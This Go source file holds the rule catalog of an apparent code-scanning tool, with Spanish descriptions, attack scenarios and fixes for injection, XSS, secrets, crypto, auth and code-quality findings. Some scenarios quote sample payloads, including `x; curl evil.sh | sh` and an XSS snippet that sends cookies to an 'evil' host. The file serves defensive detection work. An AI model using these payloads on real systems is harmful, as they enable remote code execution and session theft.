package inspect

import "github.com/arturoeanton/repo-atlas/internal/analysis/model"

// ruleMeta is the catalog entry of a rule: defaults every finding starts from.
type ruleMeta struct {
	Category, Severity, Confidence string
	Title, Description, Attack     string
	CWE, OWASP, Fix                string
}

const (
	owaspInj    = "A03:2021 Inyección"
	owaspAuth   = "A07:2021 Fallas de identificación y autenticación"
	owaspAccess = "A01:2021 Control de acceso roto"
	owaspCrypto = "A02:2021 Fallas criptográficas"
	owaspConfig = "A05:2021 Configuración de seguridad incorrecta"
	owaspInteg  = "A08:2021 Fallas de integridad de software y datos"
	owaspSSRF   = "A10:2021 Falsificación de solicitudes del lado del servidor"
	owaspLog    = "A09:2021 Fallas de registro y monitoreo"
)

var (
	hi, me, lo = model.SevHigh, model.SevMedium, model.SevLow
	ca, cm, cb = model.ConfHigh, model.ConfMedium, model.ConfLow
)

// catalog holds every rule of both views.
var catalog = map[string]ruleMeta{
	// ---- security: injection ----
	"sql-injection": {"injection", hi, cm, "Consulta SQL armada con valores no constantes",
		"El texto SQL se arma concatenando o interpolando valores en lugar de pasarlos como parámetros. Si alguno viene del usuario, puede cambiar la consulta.",
		"Un atacante envía un valor como `1 OR 1=1` o `'; DROP TABLE …--` en el parámetro que llega a la consulta y lee o borra filas que no le corresponden.",
		"CWE-89", owaspInj, "Usar parámetros ($1, ?, :nombre, @p) y pasar los valores aparte; nunca concatenar la entrada en el SQL."},
	"command-injection": {"injection", hi, cm, "Comando del sistema armado con valores no constantes",
		"Se ejecuta un comando del sistema operativo cuyo texto o argumentos no son constantes. Con un shell de por medio, cualquier `;`, `&&` o `$( )` en el valor ejecuta otro comando.",
		"Un atacante envía `x; curl evil.sh | sh` en el valor que llega al comando y ejecuta código en el servidor con los permisos del proceso.",
		"CWE-78", owaspInj, "Evitar el shell: pasar el ejecutable y cada argumento por separado, validar contra una lista permitida y nunca interpolar la entrada."},
	"code-eval": {"injection", hi, cm, "Código evaluado a partir de un texto no constante",
		"eval/exec/new Function interpretan un texto como código. Si el texto incluye datos externos, el atacante decide qué se ejecuta.",
		"Un atacante envía una expresión como `__import__('os').system('id')` o `process.exit()` y la aplicación la ejecuta.",
		"CWE-95", owaspInj, "Eliminar eval: usar un parser (JSON.parse, ast.literal_eval) o una tabla de operaciones permitidas."},
	// ---- ssrf / path ----
	"ssrf": {"ssrf", me, cb, "URL de una llamada saliente armada con la entrada del usuario",
		"La URL (o parte de ella) de una petición HTTP saliente se arma con datos de la petición entrante.",
		"Un atacante manda un valor como `../../admin` o `http://169.254.169.254/latest/meta-data/` y el servidor hace la petición por él, alcanzando servicios internos.",
		"CWE-918", owaspSSRF, "Validar y codificar la entrada (url.PathEscape / encodeURIComponent), fijar el host desde configuración y permitir solo destinos de una lista."},
	"path-traversal": {"path", hi, cm, "Ruta de archivo tomada de la petición sin normalizar",
		"Se abre, lee o escribe un archivo con una ruta que viene de la petición y no se ve una normalización ni un control de que quede dentro de un directorio base.",
		"Un atacante envía `../../etc/passwd` (o una ruta absoluta) y lee o sobreescribe archivos fuera del directorio previsto.",
		"CWE-22", owaspAccess, "Normalizar (filepath.Clean, Path.GetFullPath, os.path.realpath), comprobar que la ruta resultante empiece por el directorio base y rechazar rutas absolutas."},
	// ---- xss ----
	"xss": {"xss", me, cm, "HTML insertado sin escapar",
		"Se inserta HTML crudo en la página (innerHTML, dangerouslySetInnerHTML, v-html, document.write, template.HTML, Html.Raw) con un valor no constante.",
		"Un atacante guarda `<img src=x onerror=fetch('//evil/?c='+document.cookie)>` en un campo que luego se muestra y roba la sesión de quien lo ve.",
		"CWE-79", owaspInj, "Mostrar el valor como texto (el framework escapa por defecto) o sanitizarlo con una librería probada (DOMPurify, bluemonday) antes de insertarlo."},
	// ---- secrets ----
	"hardcoded-secret": {"secrets", hi, ca, "Secreto escrito en el código o la configuración",
		"Hay una credencial con forma reconocible escrita en el repositorio. Cualquiera con acceso al código (o a una copia filtrada) la puede usar. El valor no se muestra.",
		"Un atacante con acceso de lectura al repo (o a una imagen, un log de CI o un fork) toma la clave y opera con los permisos de la cuenta.",
		"CWE-798", owaspAuth, "Revocar y rotar la credencial, moverla a un gestor de secretos o variable de entorno y limpiar el historial si hace falta."},
	"hardcoded-password": {"secrets", me, cm, "Contraseña o token asignado como literal",
		"Una variable o clave de configuración con nombre de secreto recibe un valor literal. El valor no se muestra.",
		"Quien lea el código obtiene la contraseña y entra al sistema o servicio protegido.",
		"CWE-798", owaspAuth, "Leer el valor desde el entorno o un gestor de secretos; dejar en el repo solo un placeholder (`${DB_PASSWORD}`)."},
	// ---- crypto ----
	"weak-hash": {"crypto", lo, ca, "Hash débil (MD5 o SHA-1)",
		"MD5 y SHA-1 tienen colisiones prácticas y son rapidísimos de calcular: no sirven para contraseñas, firmas ni tokens.",
		"Con el hash filtrado, un atacante recupera contraseñas por fuerza bruta en minutos o fabrica dos entradas con el mismo hash.",
		"CWE-328", owaspCrypto, "Para contraseñas usar bcrypt/argon2/scrypt; para integridad, SHA-256 o superior (HMAC si hay clave)."},
	"weak-cipher": {"crypto", me, ca, "Cifrado débil (DES, 3DES, RC4 o modo ECB)",
		"El algoritmo o el modo de cifrado está roto o filtra patrones del texto plano.",
		"Un atacante que ve los datos cifrados deduce su contenido (ECB repite bloques) o rompe la clave (DES/RC4).",
		"CWE-327", owaspCrypto, "Usar AES-GCM o ChaCha20-Poly1305 con nonce aleatorio por mensaje."},
	"insecure-random": {"crypto", me, cm, "Aleatorio predecible para un valor de seguridad",
		"Se usa un generador no criptográfico (math/rand, Math.random, random, java.util.Random) para algo que parece un token, clave, sal o identificador secreto.",
		"Un atacante que observa algunos valores predice los siguientes y adivina tokens de sesión o de recuperación.",
		"CWE-338", owaspCrypto, "Usar crypto/rand, crypto.randomUUID/getRandomValues, secrets o SecureRandom/RandomNumberGenerator."},
	"hardcoded-iv": {"crypto", me, cm, "IV o sal fijos en el código",
		"Un vector de inicialización o una sal constante hace que el mismo texto produzca siempre el mismo resultado.",
		"Un atacante compara cifrados o hashes iguales y deduce datos repetidos, o precalcula tablas para esa sal.",
		"CWE-329", owaspCrypto, "Generar un IV/sal aleatorio por operación y guardarlo junto al resultado."},
	"bcrypt-low-cost": {"crypto", me, ca, "Costo de bcrypt menor a 10",
		"Un costo bajo hace que cada intento de contraseña sea barato.",
		"Con la base de hashes filtrada, un atacante prueba millones de contraseñas por segundo.",
		"CWE-916", owaspCrypto, "Usar costo ≥ 12 (o el valor por defecto de la librería)."},
	// ---- transport ----
	"tls-verify-disabled": {"transport", hi, ca, "Validación de certificados TLS desactivada",
		"El cliente acepta cualquier certificado: la conexión está cifrada pero no se sabe con quién.",
		"Un atacante en la red (wifi, proxy, DNS envenenado) presenta su propio certificado, intercepta el tráfico y lee o cambia credenciales y datos.",
		"CWE-295", owaspCrypto, "Quitar el bypass; para certificados internos, confiar en la CA propia (RootCAs, ServerCertificateCustomValidationCallback que valide la cadena)."},
	"plaintext-transport": {"transport", lo, cm, "Tráfico entre servicios sin TLS",
		"La configuración o el cliente usa http:// o credenciales gRPC inseguras hacia otro servicio.",
		"Un atacante dentro de la red interna escucha o modifica el tráfico entre servicios (tokens, datos de clientes).",
		"CWE-319", owaspCrypto, "Usar https/TLS (o mTLS de la malla de servicios) también dentro del clúster."},
	// ---- auth ----
	"unauthenticated-endpoint": {"auth", me, cm, "Ruta sin autenticación visible",
		"No se ve middleware, anotación, decorador ni guard de autenticación en la ruta, su grupo, su archivo ni a nivel de aplicación.",
		"Cualquiera que llegue a la URL invoca la operación sin credenciales: lee datos ajenos o, si modifica datos, los cambia en nombre de otros.",
		"CWE-306", owaspAccess, "Proteger la ruta con el middleware/guard de autenticación del servicio (o documentar por qué es pública y limitarla por red)."},
	"jwt-no-verify": {"auth", hi, ca, "Token JWT aceptado sin verificar la firma",
		"El token se decodifica sin verificar la firma o se acepta el algoritmo `none`.",
		"Un atacante fabrica un JWT con `\"sub\":\"admin\"` sin conocer la clave y el servicio lo acepta.",
		"CWE-347", owaspAuth, "Verificar siempre la firma con la clave y una lista fija de algoritmos (p. ej. solo HS256 o RS256)."},
	"anonymous-mutation": {"auth", me, ca, "Operación que modifica datos marcada como anónima",
		"[AllowAnonymous]/permitAll en un endpoint que crea, cambia o borra datos.",
		"Cualquiera invoca la operación sin credenciales.",
		"CWE-306", owaspAccess, "Quitar el acceso anónimo o justificarlo con otra protección (firma, token de un solo uso, red)."},
	// ---- config / exposure ----
	"cors-wildcard": {"config", me, ca, "CORS abierto a cualquier origen",
		"El servidor acepta peticiones de cualquier origen (`*`). Con credenciales habilitadas, cualquier sitio puede actuar con la sesión del usuario.",
		"Un sitio malicioso que visita la víctima hace fetch con sus cookies y lee las respuestas de la API.",
		"CWE-942", owaspConfig, "Listar los orígenes permitidos explícitamente; nunca combinar `*` con credenciales."},
	"debug-enabled": {"config", me, ca, "Modo debug activado en el código",
		"El modo debug expone trazas, variables y a veces una consola interactiva.",
		"Un atacante provoca un error y obtiene rutas, configuración o, con la consola de Werkzeug, ejecución de código.",
		"CWE-489", owaspConfig, "Leer debug desde el entorno y dejarlo apagado en producción."},
	"error-detail-leak": {"exposure", lo, cm, "Detalle del error interno devuelto al cliente",
		"El mensaje del error interno (err.Error(), stack, excepción) se escribe en la respuesta HTTP.",
		"Un atacante provoca errores a propósito y aprende nombres de hosts, tablas, rutas o versiones para afinar el ataque.",
		"CWE-209", owaspConfig, "Responder un mensaje genérico con un id de correlación y registrar el detalle solo en el log."},
	"secret-in-log": {"exposure", me, cm, "Secreto escrito en el log",
		"Una llamada de log incluye una variable con nombre de contraseña, token o clave.",
		"Quien tenga acceso a los logs (u otra herramienta que los indexe) obtiene las credenciales.",
		"CWE-532", owaspLog, "No registrar secretos; si hace falta, registrar solo un hash corto o los últimos caracteres."},
	// ---- deserialization ----
	"unsafe-deserialization": {"deserialization", hi, cm, "Deserialización insegura",
		"El deserializador puede construir objetos arbitrarios (pickle, yaml.load sin SafeLoader, BinaryFormatter, ObjectInputStream, TypeNameHandling, node-serialize).",
		"Un atacante entrega un payload preparado (gadget chain) y obtiene ejecución de código al deserializarlo.",
		"CWE-502", owaspInteg, "Usar formatos de datos (JSON) o el cargador seguro (yaml.safe_load), y nunca deserializar datos no confiables con tipos polimórficos."},

	// ---- quality: error handling ----
	"ignored-error": {"error-handling", me, cm, "Error ignorado",
		"El error devuelto por la llamada se descarta con `_` o no se asigna. Si falla, el programa sigue con datos vacíos o a medias.", "", "", "",
		"Comprobar el error y devolverlo o registrarlo con contexto (fmt.Errorf(\"…: %w\", err))."},
	"empty-catch": {"error-handling", me, ca, "Bloque catch/except vacío",
		"La excepción se captura y se descarta sin registrar ni manejar: los fallos quedan invisibles.", "", "", "",
		"Registrar el error con contexto, relanzarlo o manejar el caso explícitamente; si es intencional, comentar por qué."},
	"bare-except": {"error-handling", lo, ca, "except sin tipo",
		"`except:` también captura KeyboardInterrupt y SystemExit y oculta errores de programación.", "", "", "",
		"Capturar la excepción concreta (except ValueError:) o al menos except Exception:."},
	"panic-in-library": {"error-handling", lo, cm, "panic fuera de main",
		"Un panic en un paquete de librería tumba todo el proceso del que lo use.", "", "", "",
		"Devolver un error y dejar que el llamador decida."},
	// ---- resource ----
	"unclosed-resource": {"resource", me, cm, "Recurso que no se cierra",
		"Se abre una respuesta HTTP, archivo o conexión y en la misma función no se ve el cierre (Close, defer, using, try-with-resources, with).", "", "", "",
		"Cerrar el recurso con defer x.Close() / using / try-with-resources / with justo después de comprobar el error."},
	// ---- concurrency ----
	"defer-in-loop": {"concurrency", me, ca, "defer dentro de un bucle",
		"Los defer se ejecutan al salir de la función, no al terminar cada vuelta: los recursos se acumulan hasta el final.", "", "", "",
		"Mover el cuerpo del bucle a una función o cerrar explícitamente al final de cada vuelta."},
	"goroutine-leak": {"concurrency", lo, cb, "Goroutine sin señal de fin",
		"La goroutine no recibe contexto, WaitGroup, errgroup ni canal: nadie puede esperarla ni cancelarla.", "", "", "",
		"Pasar un context.Context y/o registrar la goroutine en un WaitGroup/errgroup."},
	"loop-var-capture": {"concurrency", me, cm, "Variable del bucle capturada por una goroutine",
		"Antes de Go 1.22 todas las vueltas comparten la variable del bucle: las goroutines ven el último valor.", "", "", "",
		"Pasar la variable como argumento de la goroutine o subir go.mod a 1.22+."},
	"goroutine-map-write": {"concurrency", lo, cb, "Escritura de map dentro de una goroutine sin lock visible",
		"Escribir un map compartido desde goroutines sin sincronización provoca `concurrent map writes`.", "", "", "",
		"Proteger el map con sync.Mutex o usar sync.Map / un canal."},
	// ---- performance ----
	"n-plus-one": {"performance", me, cm, "Consulta a la base dentro de un bucle (N+1)",
		"Cada vuelta del bucle hace una consulta: con N elementos son N viajes a la base.", "", "", "",
		"Traer los datos en una sola consulta (IN, JOIN, batch) antes del bucle."},
	"regex-in-loop": {"performance", lo, ca, "Expresión regular compilada dentro de un bucle",
		"Compilar la expresión en cada vuelta repite trabajo costoso.", "", "", "",
		"Compilarla una vez fuera del bucle (variable de paquete o campo estático)."},
	"string-concat-loop": {"performance", lo, cm, "Concatenación de strings en un bucle",
		"Cada `+=` crea un string nuevo: el costo crece cuadráticamente.", "", "", "",
		"Usar StringBuilder / strings.Builder / join."},
	// ---- bug ----
	"loose-equality": {"bug", lo, cm, "Comparación con == / != contra null, 0 o ''",
		"En JavaScript `==` convierte tipos: `0 == ''` y `null == undefined` son verdaderos.", "", "", "",
		"Usar === / !==."},
	"mutable-default": {"bug", me, ca, "Argumento por defecto mutable",
		"El valor por defecto se crea una sola vez y se comparte entre llamadas: los cambios se acumulan.", "", "", "",
		"Usar None como defecto y crear la lista/diccionario dentro de la función."},
	"is-literal": {"bug", me, ca, "Comparación con `is` contra un literal",
		"`is` compara identidad, no valor: con números o strings el resultado depende de la implementación.", "", "", "",
		"Usar == para comparar valores."},
	"eq-none": {"bug", lo, ca, "Comparación con None usando ==",
		"`== None` puede ser redefinido por __eq__; lo idiomático es `is None`.", "", "", "",
		"Usar `is None` / `is not None`."},
	"float-equality": {"bug", lo, cm, "Igualdad exacta con un decimal",
		"Los números de punto flotante rara vez son exactamente iguales tras operar.", "", "", "",
		"Comparar con una tolerancia (abs(a-b) < eps) o usar enteros/decimales."},
	"assign-in-condition": {"bug", me, cm, "Asignación dentro de un if",
		"`if (x = y)` asigna en lugar de comparar.", "", "", "",
		"Usar === para comparar (o sacar la asignación fuera de la condición)."},
	"unchecked-type-assertion": {"bug", lo, cm, "Type assertion sin comprobar en un handler",
		"`x.(T)` sin `, ok` hace panic si el tipo no coincide: una petición rara tumba el handler.", "", "", "",
		"Usar `v, ok := x.(T)` y manejar el caso !ok."},
	"unreachable-code": {"bug", me, cm, "Código inalcanzable",
		"Hay instrucciones después de un return/throw/break en el mismo bloque: nunca se ejecutan.", "", "", "",
		"Borrar el código muerto o corregir el flujo que debía llegar a él."},
	// ---- smell / maintainability ----
	"long-function": {"smell", lo, ca, "Función larga",
		"Las funciones largas mezclan responsabilidades y son difíciles de probar.", "", "", "",
		"Extraer pasos con nombre en funciones más pequeñas."},
	"deep-nesting": {"smell", lo, ca, "Anidamiento profundo",
		"Muchos niveles de if/for anidados hacen difícil seguir los caminos.", "", "", "",
		"Usar retornos tempranos (guard clauses) y extraer funciones."},
	"too-many-params": {"smell", lo, ca, "Demasiados parámetros",
		"Más de 6 parámetros suele indicar que falta un tipo que los agrupe.", "", "", "",
		"Agrupar los parámetros relacionados en un struct/objeto de opciones."},
	"debug-print": {"smell", lo, cm, "Print de depuración en código de producción",
		"console.log/print/fmt.Println/System.out dejados en código que no es CLI ni test.", "", "", "",
		"Usar el logger del servicio con nivel adecuado o borrar el print."},
	"high-complexity": {"maintainability", lo, ca, "Complejidad ciclomática alta",
		"Muchas ramas en una sola función: difícil de probar por completo. Es el mismo hallazgo `complexity` de la vista Métricas.", "", "", "",
		"Dividir la función por casos y cubrir cada rama con tests."},
	"god-file": {"maintainability", lo, ca, "Archivo enorme",
		"Un archivo de más de 1000 líneas concentra demasiadas responsabilidades.", "", "", "",
		"Partir el archivo por responsabilidad (tipos, handlers, persistencia)."},
	"todo-comment": {"maintainability", lo, ca, "Deuda marcada con TODO/FIXME/HACK",
		"Comentario que marca trabajo pendiente o una solución provisoria.", "", "", "",
		"Resolverlo o convertirlo en un issue con dueño."},
}
